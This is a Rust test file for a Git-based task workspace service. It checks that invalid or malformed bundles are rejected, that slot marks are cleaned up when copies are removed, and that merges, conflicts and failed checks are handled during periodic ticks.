    // A base the mirror never had: a commit only this clone holds, as the bundle's prerequisite.
    let unknown = commit(&work, "u.txt", "u\n", "Never in the mirror");
    commit(&work, "v.txt", "v\n", "On it");
    bundle_of(
        &work,
        &d.w.dir.join("thin.bundle"),
        &["task-t1", &format!("^{unknown}")],
    );
    let thin = std::fs::read(d.w.dir.join("thin.bundle")).unwrap();
    // A commit with a broken author: Git's own check of objects refuses it.
    let tip = sh(&work, &["rev-parse", "HEAD"]);
    let tree = sh(&work, &["rev-parse", &format!("{tip}^{{tree}}")]);
    write(
        &d.w.dir.join("bad-commit"),
        &format!("tree {tree}\nparent {tip}\nauthor broken\ncommitter broken\n\nBad\n"),
    );
    let bad = sh(
        &work,
        &[
            "hash-object",
            "-t",
            "commit",
            "--literally",
            "-w",
            d.w.dir.join("bad-commit").to_str().unwrap(),
        ],
    );
    sh(&work, &["update-ref", "refs/heads/task-t1", &bad]);
    bundle_of(&work, &d.w.dir.join("fsck.bundle"), &["task-t1"]);
    let fsck = std::fs::read(d.w.dir.join("fsck.bundle")).unwrap();
    // A whole history that does not start from the base (accept's `not_on_base`).
    sh(&work, &["checkout", "-q", "--orphan", "loose"]);
    let loose = commit(&work, "c.txt", "c\n", "Loose");
    sh(&work, &["update-ref", "refs/heads/task-t1", &loose]);
    bundle_of(&work, &d.w.dir.join("loose.bundle"), &["task-t1"]);
    let loose = std::fs::read(d.w.dir.join("loose.bundle")).unwrap();
    sh(&work, &["update-ref", "refs/heads/task-t1", &tip]);
    sh(&work, &["checkout", "-q", "-f", "task-t1"]);
    for (n, (why, bytes)) in [
        ("foreign", foreign),
        ("twice", twice),
        ("thin", thin),
        ("fsck", fsck),
        ("loose", loose),
    ]
    .into_iter()
    .enumerate()
    {
        let session = hex32(u8::try_from(n + 1).unwrap());
        let slot = d.slot(&session, &bytes).unwrap();
        assert_eq!(
            d.keep(&owner(), &session),
            Err(OperationError::Invalid("invalid_bundle")),
            "{why}"
        );
        assert!(!slot.exists(), "{why}: the slot stays");
        assert!(!d.kept_file(&session).exists(), "{why}: kept");
        assert_eq!(d.kept_of(), kept_before, "{why}");
        assert_eq!(
            std::fs::read(d.kept_file(&hex32(9))).unwrap(),
            good,
            "{why}"
        );
    }
    // A right bundle: kept as before.
    let right = d.work_bundle(7);
    d.kept(&hex32(7), &right);
    assert_eq!(std::fs::read(d.kept_file(&hex32(7))).unwrap(), right);
}

/// KB1 (Liza): a session is long, and other tasks go into the base meanwhile: a bundle of work begun on an
/// earlier head of the base shares its history with the base, and both keep and accept take it.
#[test]
fn keep_and_accept_take_work_begun_on_an_earlier_base() {
    let d = desk("d-keep-old-base");
    let work = d.work_bundle(1);
    let head = sh(&d.w.dir.join("session-work"), &["rev-parse", "HEAD"]);
    // The base moves on in the department's repository, and the mirror takes it (another task's prepare).
    commit(&d.w.other, "later.txt", "later\n", "Another task, merged");
    sh(&d.w.other, &["push", "-q", "origin", "main"]);
    d.w.place.prepare(&d.w.target("t2")).unwrap();
    assert_eq!(d.w.mirror_ref("refs/heads/main"), d.w.remote_main());
    let session = hex32(1);
    d.slot(&session, &work).unwrap();
    assert_eq!(
        d.keep(&owner(), &session).unwrap(),
        json!({ "outcome": "kept", "bytes": work.len() })
    );
    assert_eq!(std::fs::read(d.kept_file(&session)).unwrap(), work);
    let bundle = std::fs::File::open(d.kept_file(&session)).unwrap();
    assert_eq!(d.w.place.accept(&d.t, bundle, &head).unwrap(), head);
}

// ── The slot marks of a removed copy (F65) ─────────────────────────────────────────────────────────────
// A slot's mark `incoming/<task>/<session>.open` stays after its keep (a session's next slot takes the same
// file). It goes with the task's copy, in the step that removes the copy, when no live process holds any
// mark of the task; while one is held, `incoming/<task>` stays as it is. A keep never removes one.

/// The copy removed, no mark held: `incoming/<task>` goes with it.
#[test]
fn a_removed_copys_slot_marks_go_with_it() {
    let d = desk("d-incoming-gone");
    d.kept(&hex32(1), &d.work_bundle(1));
    d.slot(&hex32(2), &d.work_bundle(2)).unwrap();
    assert_eq!(d.keep(&owner(), &hex32(2)).unwrap()["outcome"], "kept");
    let incoming = d.w.place.root().join("incoming/t1");
    assert!(
        incoming.join(format!("{}.open", hex32(1))).exists(),
        "a keep removed its mark"
    );
    assert!(incoming.join(format!("{}.open", hex32(2))).exists());
    assert_eq!(d.remove(9), Ok(()));
    assert!(!incoming.exists(), "the slot marks outlived the copy");
}

/// The copy removed while another live process holds a slot of the task: `incoming/<task>` stays, the
/// held mark and the slot's bundle in it.
#[test]
fn a_removed_copys_slot_marks_held_by_a_live_process_stay() {
    let Some((role, scene)) = d_role() else {
        return;
    };
    let s1 = hex32(1);
    if role == "hold-slot-remove" {
        let p = Shared::of(&scene, false);
        let slot = p.open_slot(&s1).unwrap();
        std::fs::write(slot.path().join("task-t1.bundle"), b"half").unwrap();
        touch(&scene, "ready");
        std::thread::sleep(std::time::Duration::from_secs(60));
        return;
    }
    let p = Shared::of(&scene, true);
    let writer = Helper::spawn(&scene, "hold-slot-remove");
    wait_for(&scene, "ready");
    assert_eq!(p.remove("t1"), StatusCode::OK);
    let incoming = p.place.root().join("incoming/t1");
    assert!(
        incoming.join(format!("{s1}.open")).exists(),
        "a held mark removed with the copy"
    );
    assert!(incoming.join(&s1).join("task-t1.bundle").exists());
    writer.kill();
    p.passed();
}

impl Shared {
    /// The owner's REST removal of `task`'s copy, as the server runs it; its status.
    fn remove(&self, task: &str) -> StatusCode {
        let app = self.routes();
        let mut req = Request::builder()
            .method(Method::DELETE)
            .uri(format!("/{task}"))
            .body(Body::empty())
            .unwrap();
        req.extensions_mut().insert(access(true, false));
        tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap()
            .block_on(async move { app.oneshot(req).await.unwrap().status() })
    }
}

#[test]
fn the_git_config_of_a_scene_is_named_only_for_the_home_that_is_the_scene_and_a_sibling_of_its_world()
 {
    // Only temporary folders of this test are looked at: the function is pure, and nothing is written.
    let root = super::super::resources();
    let (scene, world, other) = (
        root.temp("cfg-scene").unwrap(),
        root.temp("cfg-world").unwrap(),
        root.temp("cfg-other").unwrap(),
    );
    let refused = |home: &FsPath, world: &FsPath, env_home: &FsPath| {
        std::panic::catch_unwind(|| World::config_file_of(home, world, env_home.as_os_str()))
            .is_err()
    };
    // The HOME of the process is another folder than the one given: refused.
    assert!(refused(scene.path(), world.path(), other.path()));
    // The HOME is the one given, but it is not beside the world (it lies inside a folder of its own): refused.
    let inside = scene.path().join("inside");
    std::fs::create_dir(&inside).unwrap();
    assert!(refused(&inside, world.path(), &inside));
    // The right pair: the path of the config, and the function made nothing.
    let path = World::config_file_of(scene.path(), world.path(), scene.path().as_os_str());
    assert_eq!(
        path,
        scene.path().canonicalize().unwrap().join(".gitconfig")
    );
    assert!(!path.exists());
}

#[path = "accept_kept_tests.rs"]
mod accept_kept_tests;
#[path = "check_bridge.rs"]
mod check_bridge;
#[path = "check_run_tests.rs"]
mod check_run_tests;
#[path = "delivery_tests.rs"]
mod delivery_tests;
#[path = "export_marks.rs"]
mod export_marks;
#[path = "integrate_inert.rs"]
mod integrate_inert;
#[path = "integrate_unrecorded.rs"]
mod integrate_unrecorded;
#[path = "machine_tests.rs"]
mod machine_tests;
#[path = "machines_gate.rs"]
mod machines_gate;
#[path = "reintegration_tests.rs"]
mod reintegration_tests;
#[path = "room_tests.rs"]
mod room_tests;
#[path = "rules_tests.rs"]
mod rules_tests;
#[path = "scenario.rs"]
mod scenario;
#[path = "send_own.rs"]
mod send_own;

// ── F54: the copy made at first use, and the merge the one responsible decided on ─────────────────────────────

/// A rig with `t1` prepared and one commit of `file` handed in. Returns the head.
async fn handed(rig: &Rig, file: &str) -> String {
    let (status, body) = rig
        .call(Method::POST, "/t1/prepare", Some(access(true, false)))
        .await;
    assert_eq!(status, StatusCode::CREATED, "{body}");
    let copy = rig.world.place.root().join("copies/t1");
    commit(&copy, file, "work\n", "Work");
    hand_in(&rig.world, &rig.world.target("t1"))
}

fn says(rig: &Rig, outcome: &str, head: &str, decision: Option<&str>) {
    let mut answer = json!({ "outcome": outcome, "commit": head });
    if let Some(decision) = decision {
        answer["decision"] = json!(decision);
    }
    *rig.review.lock().unwrap() = answer;
}

fn base_of_mirror(rig: &Rig) -> String {
    rig.world.mirror_ref("refs/heads/main")
}

async fn tick(rig: &Rig) {
    super::tick::once(&rig.deps, &mut Default::default()).await;
}

#[tokio::test]
async fn the_tick_merges_only_what_the_one_responsible_said_to_merge() {
    let rig = Rig::new("tick-merge");
    let head = handed(&rig, "a.txt").await;
    let base = base_of_mirror(&rig);
    for (outcome, decision) in [
        ("valid", None),
        ("valid", Some("keep")),
        ("none", Some("merge")),
    ] {
        says(&rig, outcome, &head, decision);
        tick(&rig).await;
        assert_eq!(base_of_mirror(&rig), base, "{outcome} {decision:?}");
    }
    says(&rig, "valid", &head, Some("merge"));
    let mut done = Default::default();
    super::tick::once(&rig.deps, &mut done).await;
    let merged = base_of_mirror(&rig);
    assert_ne!(merged, base);
    assert_eq!(rig.world.remote_main(), base, "nothing is sent");
    assert_eq!(rig.told.lock().unwrap().len(), 1);
    super::tick::once(&rig.deps, &mut done).await;
    assert_eq!(base_of_mirror(&rig), merged);
    assert_eq!(rig.told.lock().unwrap().len(), 1);
}

/// As assignments answers: the decision only of the head it was said about. Keeps every packet asked with.
fn decides(rig: &Rig, head: &str, decision: &str) -> (Deps, Arc<Mutex<Vec<Value>>>) {
    let asked = Arc::new(Mutex::new(Vec::new()));
    let (seen, head, decision) = (asked.clone(), head.to_owned(), decision.to_owned());
    let mut deps = rig.deps.clone();
    deps.review = Arc::new(move |_: &Principal, input: &Value| {
        seen.lock().unwrap().push(input["packet"].clone());
        let mut said = json!({ "outcome": "valid", "commit": input["head"] });
        if input["head"] == head.as_str() {
            said["decision"] = json!(decision);
        }
        said
    });
    (deps, asked)
}

#[tokio::test]
async fn keep_return_and_a_decision_of_an_old_head_build_no_packet_and_merge_nothing() {
    let rig = Rig::new("tick-no-packet");
    let head = handed(&rig, "a.txt").await;
    let base = base_of_mirror(&rig);
    for decision in ["keep", "return"] {
        let (deps, asked) = decides(&rig, &head, decision);
        super::tick::once(&deps, &mut Default::default()).await;
        assert_eq!(*asked.lock().unwrap(), vec![Value::Null], "{decision}");
    }
    commit(
        &rig.world.place.root().join("copies/t1"),
        "b.txt",
        "b\n",
        "More",
    );
    hand_in(&rig.world, &rig.world.target("t1"));
    let (deps, asked) = decides(&rig, &head, "merge");
    super::tick::once(&deps, &mut Default::default()).await;
    assert_eq!(*asked.lock().unwrap(), vec![Value::Null]);
    assert_eq!(base_of_mirror(&rig), base);
    assert!(rig.told.lock().unwrap().is_empty());
}

#[tokio::test]
async fn after_a_restart_in_the_middle_the_merge_is_found_and_not_made_twice() {
    let rig = Rig::new("tick-restart");
    let head = handed(&rig, "a.txt").await;
    says(&rig, "valid", &head, Some("merge"));
    // The merge reaches the mirror and the record cannot be saved: the process ends there.
    let (status, _) = rig
        .call(Method::POST, "/t1/check", Some(access(true, false)))
        .await;
    assert_eq!(status, StatusCode::OK);
    rig.quota.store(1, std::sync::atomic::Ordering::SeqCst);
    let (_, body) = rig
        .call(Method::POST, "/t1/integrate", Some(access(true, false)))
        .await;
    assert_eq!(body["code"], "integrated_unrecorded", "{body}");
    rig.quota
        .store(DEFAULT_QUOTA_BYTES, std::sync::atomic::Ordering::SeqCst);
    let merged = base_of_mirror(&rig);
    tick(&rig).await;
    tick(&rig).await;
    assert_eq!(base_of_mirror(&rig), merged);
    for said in rig.told.lock().unwrap().iter() {
        assert!(said.get("returned").is_none(), "{said}");
        assert_eq!(said["head"], head.as_str());
    }
    assert!(!rig.told.lock().unwrap().is_empty());
}

#[tokio::test]
async fn a_merge_that_is_refused_is_told_with_its_reason() {
    let rig = Rig::new("tick-refused");
    let head = handed(&rig, "a.txt").await;
    let base = base_of_mirror(&rig);
    says(&rig, "valid", &head, Some("merge"));
    // The department no longer gives the repository.
    *rig.target.lock().unwrap() = None;
    tick(&rig).await;
    assert_eq!(base_of_mirror(&rig), base);
    let told = rig.told.lock().unwrap();
    assert_eq!(told[0]["returned"]["reason"], "merge_refused", "{told:?}");
    assert_eq!(told[0]["returned"]["head"], head.as_str());
}

#[tokio::test]
async fn the_merge_does_not_wait_for_a_lane_that_lives_on() {
    let rig = Rig::new("tick-lane");
    let head = handed(&rig, "a.txt").await;
    let base = base_of_mirror(&rig);
    let store = (rig.deps.store)().unwrap();
    let mut data = load(&store).ok().unwrap();
    data.copies.get_mut("t1").unwrap().turns.push(TurnMark {
        started_at: 1,
        by: "mira".into(),
        boot: boot().to_owned(),
        token: "a".repeat(32),
    });
    assert!(save(&store, &mut data).is_ok());
    says(&rig, "valid", &head, Some("merge"));
    tick(&rig).await;
    assert_ne!(base_of_mirror(&rig), base);
    // The mark is still the lane's: it protects the folder, not the merge.
    assert_eq!(load(&store).ok().unwrap().copies["t1"].turns.len(), 1);
}

#[tokio::test]
async fn a_mark_that_did_not_arrive_is_told_at_the_next_tick() {
    let rig = Rig::new("tick-unsent");
    let head = handed(&rig, "a.txt").await;
    says(&rig, "valid", &head, Some("merge"));
    *rig.told_answer.lock().unwrap() = json!({ "outcome": "unavailable" });
    let mut done = Default::default();
    super::tick::once(&rig.deps, &mut done).await;
    let merged = base_of_mirror(&rig);
    *rig.told_answer.lock().unwrap() = json!({ "outcome": "written" });
    super::tick::once(&rig.deps, &mut done).await;
    assert_eq!(base_of_mirror(&rig), merged);
    let told = rig.told.lock().unwrap();
    assert_eq!(told.len(), 2);
    assert_eq!(told[0], told[1]);
}

#[tokio::test]
async fn after_a_conflict_two_ticks_make_one_new_copy_and_one_mark() {
    let rig = Rig::new("tick-conflict");
    let head = handed(&rig, "README.md").await;
    commit(&rig.world.other, "README.md", "theirs\n", "Theirs");
    sh(&rig.world.other, &["push", "-q", "origin", "main"]);
    rig.world.place.prepare(&rig.world.target("t2")).unwrap();
    let base = base_of_mirror(&rig);
    says(&rig, "valid", &head, Some("merge"));
    // As assignments does: once the task is returned its review is no longer valid.
    let mut deps = rig.deps.clone();
    let (told, review) = (rig.told.clone(), rig.review.clone());
    deps.told = Arc::new(move |_: &Principal, input: &Value| {
        told.lock().unwrap().push(input.clone());
        *review.lock().unwrap() = json!({ "outcome": "not_approved" });
        json!({ "outcome": "written" })
    });
    let copy = rig.world.place.root().join("copies/t1");
    let mut done = Default::default();
    super::tick::once(&deps, &mut done).await;
    write(
        &copy.join("mark"),
        "stays while the copy is not made again\n",
    );
    super::tick::once(&deps, &mut done).await;

    assert_eq!(base_of_mirror(&rig), base);
    assert_eq!(sh(&copy, &["rev-parse", "HEAD"]), head);
    assert_eq!(sh(&copy, &["rev-parse", "main"]), base);
    assert!(copy.join("mark").exists());
    let told = rig.told.lock().unwrap();
    assert_eq!(told.len(), 1);
    assert_eq!(told[0]["returned"]["reason"], "conflict");
    assert_eq!(told[0]["returned"]["head"], head.as_str());
    let notes = told[0]["returned"]["notes"].as_str().unwrap();
    assert!(
        notes.contains("README.md") && notes.contains("git merge main"),
        "{notes}"
    );
}

#[tokio::test]
async fn a_failed_check_returns_the_task_and_leaves_the_copy() {
    let rig = Rig::new("tick-check");
    let (status, _) = rig
        .call(Method::POST, "/t1/prepare", Some(access(true, false)))
        .await;
    assert_eq!(status, StatusCode::CREATED);
    let copy = rig.world.place.root().join("copies/t1");
    commit(&copy, "a.txt", "trailing \n", "Work");
    let head = hand_in(&rig.world, &rig.world.target("t1"));
    write(&copy.join("notes.txt"), "not handed in\n");
    says(&rig, "valid", &head, Some("merge"));
    tick(&rig).await;
    assert!(copy.join("notes.txt").exists());
    let told = rig.told.lock().unwrap();
    assert_eq!(told[0]["returned"]["reason"], "check_failed");
    assert!(
        told[0]["returned"]["notes"]
            .as_str()
            .unwrap()
            .contains("whitespace")
    );
}

#[test]
fn a_copy_is_made_at_first_use_and_one_the_owner_removed_is_not() {
    let d = desk("first-use");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let mut data = load(&d.store).ok().unwrap();
    data.copies.clear();
    assert!(save(&d.store, &mut data).is_ok());
    let copy = d.w.place.root().join("copies/t1");
    std::fs::remove_dir_all(&copy).unwrap();
    let made = |who: &Principal| {
        prepare_for(
            &d.store,
            &d.w.place,
            &d.given(),
            &ready_turn(),
            who,
            "t1",
            5,
        )
        .unwrap()
    };
    made(&app_platform::documents::crew_principal("lead", "Lead"));
    assert!(!copy.exists(), "not for one the task is not assigned to");
    made(&mira);
    assert!(copy.join("README.md").is_file());
    assert_eq!(sh(&copy, &["rev-parse", "main"]), d.w.remote_main());

    assert_eq!(d.remove(9), Ok(()));
    made(&mira);
    assert!(!copy.exists(), "the owner removed it");
}

#[path = "audit_tests.rs"]
mod audit_tests;

/// The flag's way: the board's `code` as `shared/assignments` stores it, the target chosen by it, and the copy
/// made from the ship's repository with its real origin.
#[test]
fn a_task_saved_with_code_gets_a_copy_with_the_ships_origin() {
    let w = World::new("ship-copy");
    let board = json!({ "items": [{ "id": "t1", "code": true }] });
    let ship = super::target::Ship {
        url: w.address.clone(),
        branch: "main".into(),
        entry: "e1".into(),
    };
    let target = super::target::choose(&board, "t1", Some(ship))
        .unwrap()
        .unwrap();
    let (copy, _) = w.place.prepare(&target).unwrap();
    assert_eq!(sh(&copy, &["remote", "get-url", "origin"]), w.address);
    assert_eq!(sh(&copy, &["branch", "--show-current"]), "task-t1");
}
